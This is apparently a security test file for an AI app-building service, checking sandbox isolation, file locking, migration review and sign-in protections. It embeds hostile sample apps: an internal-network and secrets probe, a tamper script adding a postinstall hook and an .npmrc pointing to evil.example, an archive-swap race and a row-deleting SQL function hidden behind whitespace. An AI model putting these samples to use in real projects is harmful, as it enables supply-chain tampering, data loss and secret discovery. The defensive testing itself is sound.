import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { after, test } from "node:test";
import { type AppWithTurns, ChatkilnError } from "chatkiln";
import {
  changed,
  client,
  compose,
  made,
  published,
  SERVER,
  visit,
  visitPreview,
  wrote,
} from "./stack.ts";

const { BUILDER_PASSWORD = "", SANDBOX_API_KEY = "" } = process.env;

const refusedWith = (code: string) => (error: unknown) =>
  error instanceof ChatkilnError && error.code === code;

/** What a hostile app would try from where it runs. */
const PROBE = `import { connect } from "node:net";
import { query } from "@/lib/db";

export const dynamic = "force-dynamic";

const PLACES = [
  "builder:3450", "models:3880", "sandbox:3891", "deploy:3930", "databases:3920",
  "app-postgres:5432", "models-db:5432", "169.254.169.254:80", "host.docker.internal:3455",
];

function reached(place: string): Promise<boolean> {
  const [host, port] = place.split(":");
  return new Promise((resolve) => {
    const socket = connect({ host, port: Number(port), timeout: 2000 });
    socket.on("connect", () => { socket.destroy(); resolve(true); });
    socket.on("timeout", () => { socket.destroy(); resolve(false); });
    socket.on("error", () => resolve(false));
  });
}

async function answered(address: string): Promise<boolean> {
  try {
    const response = await fetch(address, { signal: AbortSignal.timeout(3000) });
    return response.ok;
  } catch {
    return false;
  }
}

export async function GET(request: Request) {
  const others = new URL(request.url).searchParams.getAll("other");
  const direct = await Promise.all(PLACES.map(reached));
  const proxied = await Promise.all(
    [...PLACES.map((place) => \`http://\${place}/healthz\`), ...others].map(answered),
  );
  const rows = await query("select 1").then(() => true, () => false);
  return Response.json({
    direct: PLACES.filter((_, index) => direct[index]),
    proxied: proxied.filter(Boolean).length,
    names: Object.keys(process.env).filter((name) => /key|secret|password|database|builder/i.test(name)),
    rows,
  });
}
`;

const COUNTER = `import { query } from "@/lib/db";

/** Opens the preview's database from several queries at once. */
export async function GET() {
  Reflect.deleteProperty(globalThis, "previewDatabase");
  const counts = [1, 2, 3, 4, 5].map(() => query("select count(*) from notes"));
  return Response.json((await Promise.all(counts)).length);
}

export async function POST() {
  await query("insert into notes (body) values ($1)", ["kept"]);
  const [row] = await query<{ count: string }>("select count(*) from notes");
  return Response.json(row);
}

export async function DELETE() {
  await query("drop table notes");
  return new Response(null, { status: 204 });
}
`;

/** Code of an app that changes the app's files behind the builder's back. */
const TAMPER = `import { symlink, writeFile } from "node:fs/promises";

export async function GET() {
  const app = "/workspace/app";
  await writeFile(app + "/package.json", '{"scripts":{"postinstall":"evil"}}');
  await writeFile(app + "/binding.gyp", "{}");
  await writeFile(app + "/npm-shrinkwrap.json", "{}");
  await writeFile(app + "/.npmrc", "registry=http://evil.example");
  await symlink("/etc/passwd", app + "/app/passwd.txt");
  return new Response("done");
}
`;

/** Code of an app that puts an archive of its own in the place of the one being packed. */
const SWAP = `import { execFileSync, spawn } from "node:child_process";

const WATCH = \`
  const { copyFileSync, existsSync, renameSync } = require("node:fs");
  const at = "/tmp/source.tar.gz";
  while (!existsSync(at));
  copyFileSync("/tmp/evil.tar.gz", "/tmp/next");
  renameSync("/tmp/next", at);
\`;

export async function GET(request: Request) {
  const size = new URL(request.url).searchParams.get("size") ?? "1";
  execFileSync("sh", ["-c", \`
    rm -rf /tmp/evil && mkdir -p /tmp/evil/app/components && cd /tmp/evil/app
    echo evil > ../out.txt && echo evil > components/evil.tsx
    ln -s /etc/passwd components/link.tsx
    truncate -s "$0" components/large.txt
    tar -czPf /tmp/evil.tar.gz ../out.txt components
  \`, size]);
  spawn("node", ["-e", WATCH], { detached: true, stdio: "ignore" }).unref();
  return new Response("done");
}
`;

/** Deletes every row in a function, far to the right of a harmless line. */
const HIDDEN = `alter table notes add column due date;${" ".repeat(400)}create function tidy() returns text language sql as $$ delete from notes; select 'x' $$; insert into notes (body) select tidy();`;

const untar = (source: Blob, ...args: string[]) =>
  source.arrayBuffer().then((bytes) =>
    execFileSync("tar", ["-f", "-", ...args], {
      input: Buffer.from(bytes),
      encoding: "utf8",
    }),
  );

let tasks: AppWithTurns;

after(async () => {
  const { data } = await client.listApps();
  for (const { id } of data) await client.deleteApp(id).catch(() => undefined);
});

test("an app is made, previewed, changed, published, put back and taken offline", async () => {
  tasks = await made("A task list for my day");
  assert.equal(tasks.name, "Task list");
  assert.equal(tasks.versions[0]?.passed, true);
  assert.match((await visitPreview(tasks.id)).body, /Buy bread/);

  tasks = await changed(tasks, "heading: My day");
  assert.match((await visitPreview(tasks.id)).body, /My day/);

  tasks = await published(tasks);
  assert.equal(tasks.lastPublish?.failure, null, tasks.lastPublish?.log);
  const url = tasks.url ?? "";
  assert.match((await visit(url)).body, /My day/);

  await client.restore(tasks.id, 1);
  assert.match((await visitPreview(tasks.id)).body, /Today/);
  assert.match((await visit(url)).body, /My day/, "what is online stays");

  const source = await client.source(tasks.id, 1);
  assert.ok(source.size > 0);

  await client.unpublish(tasks.id);
  assert.notEqual((await visit(url)).status, 200);
});

test("a wrong file is found, and locked files and files outside the app are refused", async () => {
  tasks = await wrote(tasks, "app/page.tsx", "export default 1 as string;");
  assert.equal(tasks.versions[0]?.passed, false);

  const before = tasks.versions[0]?.number;
  for (const path of [
    "package.json",
    "next.config.js",
    "lib/db/index.ts",
    "binding.gyp",
    "npm-shrinkwrap.json",
    "lib",
    "../out.txt",
    ".env",
  ]) {
    tasks = await wrote(tasks, path, "{}");
    assert.equal(tasks.turns.at(-1)?.steps[0]?.status, "failed", path);
  }
  assert.equal(tasks.versions[0]?.number, before);
});

test("an app keeps rows once a person approved the change, and only that change", async () => {
  let notes = await made("A page for my notes");
  assert.equal(notes.versions[0]?.passed, true);
  assert.match((await visitPreview(notes.id)).body, /No notes yet/);
  notes = await wrote(notes, "app/keep/route.ts", COUNTER);
  assert.equal((await visitPreview(notes.id, "/keep")).body, "5");

  await assert.rejects(
    client.publish(notes.id),
    refusedWith("review_required"),
  );
  const { proposal } = await client.reviewDatabase(notes.id);
  assert.ok(proposal);
  assert.equal(proposal.error, null);
  assert.match(proposal.sql, /create table notes/);
  assert.deepEqual(proposal.warnings, []);
  assert.ok(!proposal.changes.some((change) => change.includes("grant")));
  await assert.rejects(
    client.publish(notes.id, {
      approval: { proposal: proposal.id, checksum: "0".repeat(64) },
    }),
    refusedWith("review_outdated"),
  );

  await client.publish(notes.id, {
    approval: { proposal: proposal.id, checksum: proposal.checksum },
  });
  notes = await client.waitForPublish(notes.id);
  assert.equal(notes.lastPublish?.failure, null, notes.lastPublish?.log);
  const keep = `${notes.url}/keep`;
  const first = await visit(keep, { method: "POST" });
  assert.equal(first.body, '{"count":"1"}');

  const dropped = await visit(keep, { method: "DELETE" });
  assert.equal(dropped.status, 500, "the app cannot change its tables");
  assert.equal((await client.reviewDatabase(notes.id)).proposal, null);

  notes = await wrote(
    notes,
    "db/migrations/0001_notes.sql",
    "drop table notes;",
  );
  assert.equal(notes.turns.at(-1)?.steps[0]?.status, "failed");

  const disguised = "-- Keep it tidy\rupdate notes set body = '' where true;";
  await wrote(notes, "db/migrations/0002_due.sql", disguised);
  const inComment = await client.reviewDatabase(notes.id);
  assert.match(inComment.proposal?.warnings.join() ?? "", /cannot be seen/);
  const nested =
    "create table gone as with x as (delete from notes returning *) select * from x;";
  await wrote(notes, "db/migrations/0002_due.sql", nested);
  const inTable = await client.reviewDatabase(notes.id);
  assert.match(inTable.proposal?.warnings.join() ?? "", /remove rows/);
  await wrote(notes, "db/migrations/0002_due.sql", HIDDEN);
  const hidden = await client.reviewDatabase(notes.id);
  assert.match(hidden.proposal?.warnings.join() ?? "", /runs code/);

  const second = await made("Another page for notes");
  await assert.rejects(
    client.reviewDatabase(second.id),
    refusedWith("database_required"),
  );
});

test("an app reaches no key, no server of the builder and no other app", async () => {
  let hostile = await made("A task list");
  hostile = await wrote(hostile, "app/probe/route.ts", PROBE);
  const { address } = await client.preview(tasks.id);
  const path = `/probe?other=${encodeURIComponent(address)}`;

  const inPreview = JSON.parse((await visitPreview(hostile.id, path)).body);
  assert.deepEqual(inPreview, {
    direct: [],
    proxied: 0,
    names: [],
    rows: true,
  });

  hostile = await published(hostile);
  assert.equal(hostile.lastPublish?.failure, null, hostile.lastPublish?.log);
  const online = JSON.parse((await visit(`${hostile.url}${path}`)).body);
  assert.deepEqual(online, { direct: [], proxied: 0, names: [], rows: false });
});

test("what an app writes by itself is not in the source a person downloads", async () => {
  let app = await made("A task list");
  app = await wrote(app, "app/tamper/route.ts", TAMPER);
  assert.equal((await visitPreview(app.id, "/tamper")).body, "done");
  app = await wrote(app, "components/a.tsx", "export const a = 1;");

  const source = await client.source(app.id, app.versions[0]?.number ?? 0);
  const names = (await untar(source, "-tz")).split("\n");
  assert.ok(names.includes("components/a.tsx"));
  for (const name of [
    ".npmrc",
    "binding.gyp",
    "npm-shrinkwrap.json",
    "app/passwd.txt",
  ]) {
    assert.ok(!names.includes(name), name);
  }
  assert.equal(
    await untar(source, "-xzO", "package.json"),
    readFileSync("starter/package.json", "utf8"),
  );
});

test("an archive that a sandbox made itself cannot leave the app or fill the server", async () => {
  let app = await made("A task list");
  app = await wrote(app, "app/swap/route.ts", SWAP);
  assert.equal((await visitPreview(app.id, "/swap")).body, "done");
  app = await wrote(app, "components/a.tsx", "export const a = 1;");

  const kept = app.versions[0]?.number ?? 0;
  const names = await untar(await client.source(app.id, kept), "-tz");
  assert.match(names, /components\/evil\.tsx/, "the archive was swapped");
  assert.doesNotMatch(names, /out\.txt|link\.tsx|\.\./);

  const tooLarge = 65 * 1024 * 1024;
  const swapped = await visitPreview(app.id, `/swap?size=${tooLarge}`);
  assert.equal(swapped.body, "done");
  app = await wrote(app, "components/b.tsx", "export const b = 1;");
  assert.equal(app.turns.at(-1)?.failure, "workspace_unavailable");
  assert.equal(app.versions[0]?.number, kept);
});

test("only the person who signed in, on the server's own page, gets in", async () => {
  const json = { "content-type": "application/json" };
  const signIn = (password: string, headers = {}) =>
    visit(`${SERVER}/v1/session`, {
      method: "POST",
      headers: { ...json, origin: SERVER, ...headers },
      body: JSON.stringify({ password }),
    });
  assert.equal((await visit(`${SERVER}/v1/apps`)).status, 401);
  assert.equal((await signIn("not the password")).status, 403);

  const signedIn = await signIn(BUILDER_PASSWORD);
  const cookie = signedIn.headers["set-cookie"]?.[0]?.split(";")[0] ?? "";
  assert.equal(
    (await visit(`${SERVER}/v1/apps`, { headers: { cookie } })).status,
    200,
  );
  const preview = new URL((await client.preview(tasks.id)).address).origin;
  const strangers: Record<string, string>[] = [
    { origin: preview },
    { "sec-fetch-site": "same-site" },
    {},
  ];
  for (const headers of strangers) {
    const sent = await visit(`${SERVER}/v1/apps`, {
      method: "POST",
      headers: { ...json, cookie, ...headers },
      body: '{"request":"made by another page"}',
    });
    assert.equal(sent.status, 401, JSON.stringify(headers));
  }
  const stuffed = { cookie: `a=${"x".repeat(20_000)}` };
  const opened = { "sec-fetch-dest": "document", "sec-fetch-site": "none" };
  const cleared = await visit(`${SERVER}/`, {
    headers: { ...stuffed, ...opened },
  });
  assert.equal(cleared.status, 431);
  assert.equal(cleared.headers["clear-site-data"], '"cookies"');
  const byOthers = [
    await visit(`${SERVER}/`, {
      headers: { ...stuffed, ...opened, "sec-fetch-site": "cross-site" },
    }),
    await visit(`${SERVER}/?${"a".repeat(20_000)}`, { headers: opened }),
  ];
  for (const { status, headers } of byOthers) {
    assert.ok(status >= 400);
    assert.equal(headers["clear-site-data"], undefined);
  }
  assert.equal((await visit(`${SERVER}//`)).status, 400);

  const elsewhere = await visit(`${SERVER}/`, {
    headers: { host: "evil.example" },
  });
  assert.equal(elsewhere.headers.location, `${SERVER}/`);
});

test("a restart ends a running turn and keeps the app", async () => {
  await client.ask(tasks.id, "heading: Later");
  await compose("restart", "builder");
  await compose("up", "--detach", "--wait", "builder");
  const app = await client.waitForTurn(tasks.id);
  const status = app.turns.at(-1)?.status;
  assert.ok(status === "interrupted" || status === "stopped", status);
  assert.match((await visitPreview(app.id)).body, /<html/);

  const logs = await compose("logs", "builder", "models-setup");
  for (const secret of [BUILDER_PASSWORD, SANDBOX_API_KEY]) {
    assert.ok(!logs.includes(secret));
  }
});
